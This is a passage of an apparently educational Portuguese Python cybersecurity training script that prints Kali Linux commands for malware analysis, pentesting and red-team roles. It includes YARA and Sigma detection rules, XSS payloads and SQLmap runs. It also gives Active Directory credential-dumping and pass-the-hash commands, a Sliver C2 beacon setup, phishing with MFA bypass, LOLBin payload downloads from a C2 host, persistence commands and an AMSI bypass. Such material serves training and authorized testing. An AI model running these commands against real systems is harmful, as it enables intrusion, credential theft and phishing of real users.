    section_header(5, "ANALISTA DE MALWARE", "Engenharia Reversa · Sandboxing · IOCs · Yara Rules")

    # 5.1 Análise Estática
    subsection("5.1 · ANÁLISE ESTÁTICA — Ficheiros Suspeitos", 5)
    SAMPLE = "/tmp/sample_test.bin"
    # Criar ficheiro de teste inofensivo
    run(f"echo 'AOFR TECH TEST SAMPLE - NOT MALWARE' > {SAMPLE}")
    cmd_info(f"Identificar tipo de ficheiro: {SAMPLE}")
    run(f"file {SAMPLE} 2>/dev/null")
    cmd_info("Calcular hashes")
    run(f"sha256sum {SAMPLE} 2>/dev/null")
    run(f"md5sum {SAMPLE} 2>/dev/null")
    cmd_info("Extrair strings do ficheiro")
    run(f"strings {SAMPLE} | head -30 2>/dev/null")
    run(f"strings -n 8 {SAMPLE} | grep -E 'http|https|cmd|powershell|reg' 2>/dev/null || echo 'Nenhuma string suspeita'")
    run(f"strings {SAMPLE} | grep -E '[0-9]{{1,3}}\\.[0-9]{{1,3}}\\.[0-9]{{1,3}}\\.[0-9]{{1,3}}' 2>/dev/null || echo 'Nenhum IP encontrado'")
    cmd_info("Verificar hash no VirusTotal (API)")
    HASH = run(f"sha256sum {SAMPLE} | cut -d' ' -f1", capture=True)
    if HASH:
        run(f'curl -s "https://www.virustotal.com/api/v3/files/{HASH}" -H "x-apikey: SEU_API_KEY" | python3 -m json.tool 2>/dev/null | grep -E "malicious|suspicious"', dry=True)
    cmd_info("Verificar se está comprimido com UPX")
    run(f"upx -t {SAMPLE} 2>/dev/null || echo 'UPX não instalado ou ficheiro não comprimido'")
    divider(5)

    # 5.2 Análise Dinâmica
    subsection("5.2 · ANÁLISE DINÂMICA — Sandbox e Monitorização", 5)
    warn("NUNCA execute malware fora de VM/sandbox isolada!")
    cmd_info("Instalar Cuckoo Sandbox")
    run("pip3 install cuckoo 2>/dev/null", dry=True)
    run("cuckoo init 2>/dev/null", dry=True)
    cmd_info("Submeter amostra para análise Cuckoo")
    run("cuckoo submit --timeout 120 ficheiro_suspeito.exe 2>/dev/null", dry=True)
    cmd_info("strace — monitorizar chamadas de sistema")
    run(f"strace -f -e trace=network,file ls /tmp 2>&1 | head -20" if check_tool("strace") else "echo 'strace não disponível'")
    cmd_info("Capturar tráfego de rede durante execução")
    if check_tool("tcpdump"):
        run("sudo tcpdump -i lo -c 20 -w /tmp/malware_traffic_aofr.pcap 2>/dev/null &")
        time.sleep(2)
        run("sudo pkill tcpdump 2>/dev/null")
        run("ls -la /tmp/malware_traffic_aofr.pcap 2>/dev/null")
    else:
        warn("tcpdump não disponível")
    if check_tool("tshark"):
        run("tshark -r /tmp/malware_traffic_aofr.pcap -T fields -e ip.dst -e dns.qry.name 2>/dev/null | sort -u | head -20")
    divider(5)

    # 5.3 Regras YARA
    subsection("5.3 · YARA + SIGMA — Regras de Detecção", 5)
    YARA_FILE = "/tmp/lockbit_aofr.yar"
    cmd_info(f"Criar regra YARA para LockBit: {YARA_FILE}")
    yara_rule = '''rule LockBit_Ransomware_Angola {
    meta:
        description = "Detecta variante LockBit encontrada em Angola 2025"
        author      = "SOC Angola - AOFR TECH"
        date        = "2025-01-01"
        severity    = "critical"
    strings:
        $str1 = "LockBit" nocase
        $str2 = ".lockbit" nocase
        $str3 = "All your files are encrypted" nocase
        $str4 = { 4D 5A 90 00 03 00 00 00 }
        $str5 = "README_RANSOM.txt" nocase
        $c2_ip = "91.108.4.0"
    condition:
        uint16(0) == 0x5A4D and 3 of ($str*) or $c2_ip
}'''
    with open(YARA_FILE, "w") as f:
        f.write(yara_rule)
    success(f"Regra YARA guardada em {YARA_FILE}")
    if check_tool("yara"):
        cmd_info("Executar scan YARA em /tmp")
        run(f"yara {YARA_FILE} /tmp/ -r 2>/dev/null | head -20 || echo 'Nenhuma detecção (sistema limpo)'")
    else:
        warn("YARA não instalado. Execute: sudo apt install yara -y")
    SIGMA_FILE = "/tmp/lockbit_sigma_aofr.yml"
    cmd_info(f"Criar regra Sigma para SIEM: {SIGMA_FILE}")
    sigma_rule = '''title: LockBit Ransomware Activity - AOFR TECH
status: experimental
description: Detecta actividade do LockBit em logs Windows - Angola SOC
author: Alfredo Ociola Francisco Romano
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        CommandLine|contains:
            - "vssadmin delete shadows"
            - "bcdedit /set recoveryenabled No"
            - "wbadmin delete catalog"
    condition: selection
level: critical
'''
    with open(SIGMA_FILE, "w") as f:
        f.write(sigma_rule)
    success(f"Regra Sigma guardada em {SIGMA_FILE}")
    divider(5)

    # Cenário Real
    scenario_header("RANSOMWARE EMPRESA LUANDA — IDENTIFICAÇÃO E IOCs")
    cmd_info("PASSO 1 · Hash e pesquisa inicial")
    run(f"sha256sum {SAMPLE} 2>/dev/null")
    cmd_info("PASSO 2 · Análise estática rápida — strings suspeitas")
    run(f"strings {SAMPLE} | grep -E 'http|\\.ru|\\.cn|C2|command' | head -10 || echo 'Nenhuma string suspeita encontrada'")
    cmd_info("PASSO 3 · Submeter ao ANY.RUN via API")
    run('curl -X POST "https://api.any.run/v1/analysis" -H "Authorization: API-Key SEU_KEY" -F "file=@ficheiro_suspeito.exe"', dry=True)
    cmd_info("PASSO 4 · Scan preventivo nas máquinas da rede")
    if check_tool("yara"):
        run(f"yara {YARA_FILE} /tmp/ -r 2>/dev/null && echo 'Scan completo'")
    cmd_info("PASSO 5 · Distribuir IOCs via MISP")
    run('python3 -c "from pymisp import PyMISP; print(\'PyMISP disponível\')" 2>/dev/null || echo "pymisp não instalado. Execute: pip3 install pymisp"')
    divider(5)

    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 06 · PEN TESTER
# ─────────────────────────────────────────────
def area_06():
    section_header(6, "TESTADOR DE PENETRAÇÃO", "Ethical Hacking · OWASP · Bug Bounty · Kali Linux")

    # 6.1 Recon OSINT
    subsection("6.1 · RECON — OSINT e Reconhecimento Passivo", 6)
    DOMAIN = "exemplo.ao"
    cmd_info(f"theHarvester — emails, subdomínios, IPs para: {DOMAIN}")
    if check_tool("theHarvester"):
        run(f"theHarvester -d {DOMAIN} -b google,bing -l 100 -f /tmp/osint_aofr.html 2>/dev/null | tail -20")
    else:
        warn("theHarvester não instalado. Execute: sudo apt install theharvester -y")
    cmd_info("amass — descoberta de subdomínios")
    if check_tool("amass"):
        run(f"amass enum -d {DOMAIN} -passive -o /tmp/subdominios_aofr.txt 2>/dev/null | head -10")
    else:
        warn("amass não instalado. Execute: sudo apt install amass -y")
    cmd_info("DNS Reconnaissance")
    if check_tool("dig"):
        run(f"dig {DOMAIN} ANY +noall +answer 2>/dev/null | head -10")
        run(f"dig {DOMAIN} MX +short 2>/dev/null")
        run(f"nslookup -type=TXT {DOMAIN} 2>/dev/null | head -10")
    cmd_info("Verificar transferência de zona DNS (misconfiguration)")
    run(f"dig axfr @ns1.{DOMAIN} {DOMAIN} 2>/dev/null | head -20 || echo 'Transferência de zona não permitida'")
    divider(6)

    # 6.2 Nmap + Gobuster
    subsection("6.2 · NMAP + GOBUSTER — Enumeração Profissional", 6)
    TARGET = "127.0.0.1"
    cmd_info(f"Nmap — scan de descoberta: {TARGET}")
    if check_tool("nmap"):
        run(f"nmap -sn {TARGET}/24 2>/dev/null | head -20")
        cmd_info("Nmap — scan de portas top 1000")
        run(f"sudo nmap -sS -sV --top-ports 100 -T4 {TARGET} 2>/dev/null | head -30")
        cmd_info("Nmap — scripts NSE (banner, http-title)")
        run(f"nmap -sV --script=banner,http-title {TARGET} 2>/dev/null | head -30")
        cmd_info("Nmap — verificar SMB e EternalBlue")
        run(f"sudo nmap --script smb-enum-shares,smb-vuln-ms17-010 -p 445 {TARGET} 2>/dev/null | head -20")
    else:
        warn("nmap não instalado. Execute: sudo apt install nmap -y")
    cmd_info("gobuster — descoberta de directórios web")
    if check_tool("gobuster"):
        WORDLIST = "/usr/share/wordlists/dirbuster/directory-list-2.3-small.txt"
        if os.path.exists(WORDLIST):
            run(f"gobuster dir -u http://{TARGET} -w {WORDLIST} -x php,html,txt -t 20 -o /tmp/gobuster_aofr.txt 2>/dev/null | head -20")
        else:
            warn(f"Wordlist não encontrada: {WORDLIST}. Execute: sudo apt install wordlists -y")
    else:
        warn("gobuster não instalado. Execute: sudo apt install gobuster -y")
    cmd_info("ffuf — fuzzing avançado")
    if check_tool("ffuf"):
        WORDLIST2 = "/usr/share/wordlists/dirb/common.txt"
        if os.path.exists(WORDLIST2):
            run(f"ffuf -u http://{TARGET}/FUZZ -w {WORDLIST2} -mc 200,301,302 2>/dev/null | head -20")
    else:
        warn("ffuf não instalado. Execute: sudo apt install ffuf -y")
    divider(6)

    # 6.3 Web Pentesting
    subsection("6.3 · WEB PENTESTING — OWASP TOP 10", 6)
    cmd_info("SQLmap — SQL Injection automatizado")
    if check_tool("sqlmap"):
        run(f"sqlmap -u 'http://{TARGET}/produto?id=1' --dbs --batch --level=1 --risk=1 2>/dev/null | tail -15")
    else:
        warn("sqlmap não instalado. Execute: sudo apt install sqlmap -y")
    cmd_info("Payloads XSS para teste manual")
    xss_payloads = [
        '<script>alert("XSS-AOFR")</script>',
        '"><img src=x onerror=alert(1)>',
        '<svg onload=alert(document.domain)>',
    ]
    for p in xss_payloads:
        info(f"Payload: {p}")
    cmd_info("Testar IDOR (Insecure Direct Object Reference) — curl")
    run(f"curl -s 'http://{TARGET}/users/1/balance' -H 'Cookie: session=TOKEN_VALIDO' 2>/dev/null | head -5 || echo 'Endpoint não disponível'")
    run(f"curl -s 'http://{TARGET}/users/2/balance' -H 'Cookie: session=TOKEN_VALIDO' 2>/dev/null | head -5 || echo 'Endpoint não disponível'")
    cmd_info("Testar JWT — decodificar sem verificar assinatura")
    TOKEN = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFPRlIgVEVDSCIsImlhdCI6MTUxNjIzOTAyMn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    run(f"""python3 -c "
import base64, json
token = '{TOKEN}'
parts = token.split('.')
try:
    header  = json.loads(base64.b64decode(parts[0] + '=='))
    payload = json.loads(base64.b64decode(parts[1] + '=='))
    print('Header:', header)
    print('Payload:', payload)
except Exception as e:
    print('Erro ao decodificar JWT:', e)
" 2>/dev/null""")
    divider(6)

    # 6.4 Active Directory
    subsection("6.4 · ACTIVE DIRECTORY — Kerberoasting, BloodHound, Responder", 6)
    cmd_info("Kerberoasting — extrair tickets de serviço")
    if check_tool("impacket-GetUserSPNs"):
        run("impacket-GetUserSPNs empresa.ao/utilizador:password -dc-ip 192.168.1.10 -request 2>/dev/null | head -20", dry=True)
    else:
        warn("impacket não instalado. Execute: sudo apt install impacket-scripts -y")
    cmd_info("BloodHound — colectar dados do Active Directory")
    if check_tool("bloodhound-python"):
        run("bloodhound-python -u utilizador -p password -d empresa.ao -dc 192.168.1.10 -c All 2>/dev/null", dry=True)
    else:
        warn("bloodhound-python não instalado. Execute: pip3 install bloodhound")
    cmd_info("Responder — capturar hashes NTLM na rede")
    run("sudo responder -I eth0 -wrf 2>/dev/null", dry=True)
    cmd_info("Hashcat — quebrar hashes Kerberoast")
    if check_tool("hashcat"):
        run("hashcat -m 13100 /tmp/kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt --force 2>/dev/null", dry=True)
    else:
        warn("hashcat não instalado. Execute: sudo apt install hashcat -y")
    cmd_info("CrackMapExec — verificar credenciais na rede")
    if check_tool("crackmapexec"):
        run("crackmapexec smb 192.168.1.0/24 2>/dev/null | head -10", dry=True)
    else:
        warn("crackmapexec não instalado. Execute: sudo apt install crackmapexec -y")
    divider(6)

    # Cenário Real
    scenario_header("PEN TEST API — FINTECH ANGOLANA")
    cmd_info("PASSO 1 · Enumeração de endpoints da API com ffuf")
    run("ffuf -u https://api.fintech.ao/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,201,301,302,401,403 2>/dev/null | head -20", dry=True)
    cmd_info("PASSO 2 · Testar IDOR em endpoint de transferência")
    run("curl -s https://api.fintech.ao/users/1001/balance -H 'Authorization: Bearer TOKEN' 2>/dev/null | head -5", dry=True)
    run("curl -s https://api.fintech.ao/users/1002/balance -H 'Authorization: Bearer TOKEN' 2>/dev/null | head -5", dry=True)
    cmd_info("PASSO 3 · SQL Injection na API")
    run("sqlmap -u 'https://api.fintech.ao/transactions?id=1' -H 'Authorization: Bearer TOKEN' --batch --dbs --risk=2 --level=3 2>/dev/null", dry=True)
    cmd_info("PASSO 4 · Verificar rate limiting (20 tentativas de login)")
    run("""for i in $(seq 1 5); do
  echo -n "Tentativa $i: "
  curl -s -o /dev/null -w "%{http_code}" -X POST https://httpbin.org/post \
    -d "{\"email\":\"admin@fintech.ao\",\"password\":\"senha$i\"}" 2>/dev/null || echo 'N/A'
done""")
    cmd_info("PASSO 5 · Documentar descobertas CVSS")
    info("IDOR em /users/{id}/balance       → CVSS 9.1 (Critical)")
    info("SQLi em /transactions              → CVSS 9.8 (Critical)")
    info("Sem rate limiting em /auth/login   → CVSS 7.5 (High)")
    divider(6)

    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 07 · RED TEAM
# ─────────────────────────────────────────────
def area_07():
    section_header(7, "OPERADOR DE RED TEAM", "APT Simulation · C2 · Social Engineering · Purple Team")

    # 7.1 Sliver C2
    subsection("7.1 · SLIVER C2 — Configuração e Operação", 7)
    warn("APENAS para operações Red Team com autorização escrita!")
    cmd_info("Instalar Sliver C2 Framework")
    run("curl https://sliver.sh/install | sudo bash", dry=True)
    cmd_info("Iniciar servidor Sliver")
    run("sudo sliver-server &", dry=True)
    cmd_info("Gerar implant beacon HTTPS")
    run("generate beacon --http https://c2.redteam.ao:443 --os windows --arch amd64 --name beacon_banco", dry=True)
    cmd_info("Gerar implant beacon mTLS (mais furtivo)")
    run("generate beacon --mtls c2.redteam.ao:8888 --os windows --arch amd64 --format exe", dry=True)
    cmd_info("Iniciar listener HTTPS no Sliver")
    run("https -L 0.0.0.0 -l 443", dry=True)
    cmd_info("Listar beacons activos e interagir")
    run("beacons", dry=True)
    run("use BEACON_ID", dry=True)
    divider(7)

    # 7.2 Post-Exploitation
    subsection("7.2 · POST-EXPLOITATION — Movimento Lateral", 7)
    cmd_info("BloodHound — mapear AD para caminhos de ataque")
    run("bloodhound-python -u utilizador -p password -d empresa.ao -c All --zip 2>/dev/null", dry=True)
    cmd_info("CrackMapExec — enumerar rede e executar comandos")
    run("crackmapexec smb 192.168.1.0/24 2>/dev/null", dry=True)
    run("crackmapexec smb 192.168.1.10 -u admin -p 'Password@2025' -x 'whoami /all' 2>/dev/null", dry=True)
    cmd_info("impacket-secretsdump — dump de hashes do domínio")
    run("impacket-secretsdump empresa.ao/admin:password@192.168.1.10 2>/dev/null", dry=True)
    cmd_info("AS-REP Roasting — contas sem pré-autenticação Kerberos")
    run("impacket-GetNPUsers empresa.ao/ -dc-ip 192.168.1.10 -no-pass -usersfile /tmp/users.txt 2>/dev/null", dry=True)
    cmd_info("Golden Ticket — com hash KRBTGT")
    run("impacket-ticketer -nthash KRBTGT_HASH -domain-sid S-1-5-21-... -domain empresa.ao administrador 2>/dev/null", dry=True)
    cmd_info("Pass-the-Hash via PsExec")
    run("impacket-psexec empresa.ao/Administrador@192.168.1.10 -hashes :NTHASH_AQUI 2>/dev/null", dry=True)
    divider(7)

    # 7.3 Phishing GoPhish
    subsection("7.3 · GOPHISH + EVILGINX2 — Phishing e MFA Bypass", 7)
    warn("APENAS para campanhas de phishing autorizadas (Red Team / Awareness)!")
    cmd_info("Instalar GoPhish")
    run("wget https://github.com/gophish/gophish/releases/download/v0.12.1/gophish-v0.12.1-linux-64bit.zip -O /tmp/gophish.zip 2>/dev/null", dry=True)
    run("unzip /tmp/gophish.zip -d /tmp/gophish/ 2>/dev/null && chmod +x /tmp/gophish/gophish", dry=True)
    cmd_info("Iniciar GoPhish (porta 3333)")
    run("/tmp/gophish/gophish & 2>/dev/null", dry=True)
    cmd_info("Clonar página web para Landing Page (wget)")
    run("wget -r -p -e robots=off --level=1 https://portal.banco.ao/ -P /tmp/clone_banco/ 2>/dev/null", dry=True)
    cmd_info("HTTrack — alternativa para clonar site")
    run("httrack https://portal.banco.ao/ -O /tmp/clone_banco_ht/ 2>/dev/null", dry=True)
    cmd_info("EvilGinx2 — phishing com bypass MFA")
    run("git clone https://github.com/kgretzky/evilginx2 /tmp/evilginx2 2>/dev/null && cd /tmp/evilginx2 && go build 2>/dev/null", dry=True)
    divider(7)

    # 7.4 Evasão EDR
    subsection("7.4 · EVASÃO EDR — LOLBins, Persistência, Process Injection", 7)
    warn("APENAS em ambientes de teste/laboratório com autorização!")
    cmd_info("LOLBins — certutil (download e decode)")
    run("certutil.exe -urlcache -f http://c2.red.ao/payload.b64 payload.b64", dry=True)
    cmd_info("LOLBins — execução via regsvr32")
    run("regsvr32 /s /n /u /i:http://c2.red.ao/payload.sct scrobj.dll", dry=True)
    cmd_info("Persistência — Registry Run Key (Windows)")
    run('reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v Updater /t REG_SZ /d "C:\\ProgramData\\updater.exe" /f', dry=True)
    cmd_info("Persistência — Scheduled Task")
    run('schtasks /create /tn "WindowsUpdate" /tr "C:\\ProgramData\\updater.exe" /sc onlogon /ru SYSTEM /f', dry=True)
    cmd_info("Process Injection Linux (GDB)")
    run("sudo gdb -p $(pgrep apache2 | head -1) -batch -ex \"call (void*)mmap(0,4096,7,34,-1,0)\" -ex \"quit\"", dry=True)
    cmd_info("AMSI Bypass PowerShell")
    info('[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils")')
    info('.GetField("amsiInitFailed","NonPublic,Static").SetValue($null,$true)')
    divider(7)

    # Cenário Real
    scenario_header("RED TEAM OPERATION — BANCO ANGOLANO (8 SEMANAS)")
    cmd_info("SEMANA 1-2 · OSINT Profundo")
    run("theHarvester -d banco.ao -b all -l 500 -f /tmp/osint_banco_aofr.html 2>/dev/null | head -10" if check_tool("theHarvester") else "echo 'theHarvester não instalado'", dry=True)
    run("amass enum -d banco.ao -passive -o /tmp/subdominios_banco.txt 2>/dev/null | head -10" if check_tool("amass") else "echo 'amass não instalado'", dry=True)
    cmd_info("SEMANA 2 · Spear Phishing via GoPhish")
    info("Email personalizado com OSINT LinkedIn + contexto bancário")
    cmd_info("SEMANA 3 · Pós-comprometimento (beacon Sliver activo)")
    run("shell 'whoami /all'", dry=True)
    run("shell 'net group Domain Admins /domain'", dry=True)
    cmd_info("SEMANA 4 · Enumeração AD com BloodHound")
    run("bloodhound-python -u comprometido -p hash -d banco.ao -c All --hashes 2>/dev/null", dry=True)
    cmd_info("SEMANA 5 · Kerberoasting + Hashcat")
    run("impacket-GetUserSPNs banco.ao/user:pass -dc-ip 192.168.1.1 -request -outputfile /tmp/kerb_banco.txt 2>/dev/null", dry=True)
    run("hashcat -m 13100 /tmp/kerb_banco.txt /usr/share/wordlists/rockyou.txt --rules-file /usr/share/hashcat/rules/best64.rule --force 2>/dev/null", dry=True)
    cmd_info("SEMANA 6 · Acesso silencioso ao sistema core bancário")
    run("crackmapexec smb 192.168.100.10 -u 'DomainAdmin' -p 'CrackedPass@123' -x 'dir C:\\CoreBanking\\' 2>/dev/null", dry=True)
    cmd_info("SEMANA 8 · Relatório Executivo")
    info("Criticidade: CRÍTICO — Acesso total ao sistema bancário core")
    info("Blue Team não detectou comprometimento por 6 semanas")
    info("Recomendações: MFA universal, AD hardening, SIEM tuning")
    divider(7)

    pause_menu()

# ─────────────────────────────────────────────
#  REFERÊNCIA RÁPIDA
# ─────────────────────────────────────────────
def quick_reference():
    section_header(0, "REFERÊNCIA RÁPIDA", "Comandos Essenciais Kali Linux — AOFR TECH")

    tables = {
        "REDE E SCAN": [
            ("nmap -sS -sV -sC -O -p- TARGET",                  "Scan completo profissional"),
            ("nmap --script vuln TARGET",                         "Scan de vulnerabilidades NSE"),
            ("nmap -sU --top-ports 100 TARGET",                  "Scan UDP portas comuns"),
            ("masscan -p1-65535 TARGET --rate=10000",            "Scan rápido de portas"),
            ("ss -tulpn | grep LISTEN",                          "Portas abertas localmente"),
            ("tcpdump -i eth0 -w captura.pcap",                  "Capturar tráfego de rede"),
            ("tshark -r captura.pcap -Y http -T fields -e http.host", "Filtrar HTTP no pcap"),
        ],
        "PASSWORDS E CREDENCIAIS": [
            ("hashcat -m 1000 hashes.txt rockyou.txt",           "Quebrar hashes NTLM"),
            ("hashcat -m 13100 kerb_hashes.txt rockyou.txt",     "Quebrar Kerberoast"),
            ("hashcat -m 5600 ntlmv2.txt rockyou.txt",           "Quebrar NTLMv2"),
            ("john --wordlist=rockyou.txt hashes.txt",           "John The Ripper"),
            ("hydra -l admin -P rockyou.txt ssh://192.168.1.1",  "Brute force SSH"),
            ("medusa -h 192.168.1.1 -u admin -P wordlist.txt -M ssh", "Medusa brute force"),
        ],
        "EXPLORAÇÃO": [
            ("msfconsole",                                        "Iniciar Metasploit Framework"),
            ("msfvenom -p linux/x64/meterpreter/reverse_tcp ...", "Gerar payload Linux"),
            ("msfvenom -p windows/x64/meterpreter/reverse_tcp ...", "Gerar payload Windows"),
            ("sqlmap -u 'URL?id=1' --dbs --batch",               "SQL Injection automatizado"),
            ("searchsploit 'apache 2.4'",                        "Pesquisar exploits locais"),
            ("searchsploit -m linux/remote/44298.py",            "Copiar exploit para uso"),
        ],
        "FORENSE E IR": [
            ("dd if=/dev/sda of=/external/disk.img bs=4M status=progress", "Imagem forense de disco"),
            ("sha256sum ficheiro.img > ficheiro.sha256",          "Calcular hash SHA-256"),
            ("strings ficheiro | grep -E 'http|password|token'", "Extrair strings suspeitas"),
            ("file ficheiro_desconhecido",                        "Identificar tipo de ficheiro"),
            ("exiftool foto.jpg",                                 "Extrair metadados EXIF"),
            ("foremost -i disk.img -o /tmp/carved/",             "Recuperar ficheiros eliminados"),
            ("vol -f ram.dump windows.pslist",                    "Listar processos em dump RAM"),
        ],
        "ACTIVE DIRECTORY": [
            ("bloodhound-python -u user -p pass -d dom.ao -c All", "Recolher dados AD BloodHound"),
            ("impacket-GetUserSPNs dom.ao/user:pass -dc-ip IP -request", "Kerberoasting"),
            ("impacket-GetNPUsers dom.ao/ -usersfile users.txt -no-pass", "AS-REP Roasting"),
            ("impacket-secretsdump dom.ao/admin:pass@IP",        "Dump de hashes do domínio"),
            ("crackmapexec smb 192.168.1.0/24 -u user -p pass",  "Verificar credenciais na rede"),
            ("impacket-psexec dom.ao/admin:pass@IP",             "Shell remota via SMB"),
            ("impacket-wmiexec dom.ao/admin:pass@IP",            "Shell remota via WMI"),
        ],
    }

    for cat, cmds in tables.items():
        color = C.CYAN if "REDE" in cat else C.ORANGE if "PASSWORD" in cat else C.RED if "EXPLOR" in cat else C.PURPLE if "FORENSE" in cat else C.YELLOW
        print()
        print(color + C.BOLD + f"  ▌ {cat}" + C.RESET)
        print(C.LINE + "  " + "─" * 90 + C.RESET)
        for cmd_str, desc in cmds:
            print(f"  {C.GREEN}{cmd_str:<52}{C.RESET}  {C.DIM}{desc}{C.RESET}")
        print()

    pause_menu()

# ─────────────────────────────────────────────
#  MENU PRINCIPAL
# ─────────────────────────────────────────────
def menu():
    areas = [
        (1, "ANALISTA DE SEGURANÇA",      "Blue Team · SIEM · Threat Intel",          C.CYAN),
        (2, "ENGENHEIRO DE SEGURANÇA",    "Firewall · VPN · DevSecOps · Hardening",   C.ORANGE),
        (3, "RESPOSTA A INCIDENTES",      "IR · Contenção · Erradicação · Recuperação",C.GREEN),
        (4, "FORENSE DIGITAL",            "Evidências · Cadeia de Custódia · Tribunal",C.PURPLE),
        (5, "ANALISTA DE MALWARE",        "Engenharia Reversa · YARA · Sandbox",       C.RED),
        (6, "TESTADOR DE PENETRAÇÃO",     "Ethical Hacking · OWASP · Bug Bounty",     C.YELLOW),
        (7, "OPERADOR DE RED TEAM",       "APT Simulation · C2 · Social Engineering", C.PINK),
        (8, "REFERÊNCIA RÁPIDA",          "Todos os comandos essenciais",              C.WHITE),
        (0, "SAIR",                       "",                                          C.DIM),
    ]

    while True:
        banner()
        w = shutil.get_terminal_size((100, 30)).columns
        print(C.BOLD + C.WHITE + "  SELECCIONE UMA ÁREA:" + C.RESET)
        print()
        for num, title, sub, color in areas:
            badge = f"[{num:02d}]" if num > 0 else "[ 0]"
            print(f"  {color}{C.BOLD}{badge}{C.RESET}  {color}{title:<34}{C.RESET}  {C.DIM}{sub}{C.RESET}")
        print()
        print(C.CYAN + "═" * w + C.RESET)
        choice = input(C.CYAN + "  aofr@tech:~$ " + C.RESET).strip()

        fn_map = {
            "1": area_01, "2": area_02, "3": area_03, "4": area_04,
            "5": area_05, "6": area_06, "7": area_07, "8": quick_reference,
        }

        if choice == "0":
            print()
            print(C.ORANGE + C.BOLD + "  AOFR TECH · Atitude · Orientação · Força · Resultado" + C.RESET)
            print(C.DIM   + "  Alfredo Ociola Francisco Romano · Angola 2025" + C.RESET)
            print()
            sys.exit(0)
        elif choice in fn_map:
            fn_map[choice]()
        else:
            warn("Opção inválida. Tente novamente.")
            time.sleep(1)

# ─────────────────────────────────────────────
#  ENTRY POINT
# ─────────────────────────────────────────────
if __name__ == "__main__":
    # Verificar Python 3
    if sys.version_info < (3, 7):
        print("Python 3.7+ necessário.")
        sys.exit(1)

    # Modo não-interactivo: executar área passada como argumento
    if len(sys.argv) > 1:
        area_arg = sys.argv[1]
        fn_map = {
            "1": area_01, "2": area_02, "3": area_03, "4": area_04,
            "5": area_05, "6": area_06, "7": area_07, "8": quick_reference,
        }
        if area_arg in fn_map:
            banner()
            fn_map[area_arg]()
        else:
            print(f"Uso: python3 aofr_tech_cyberkit.py [1-8]")
    else:
        menu()
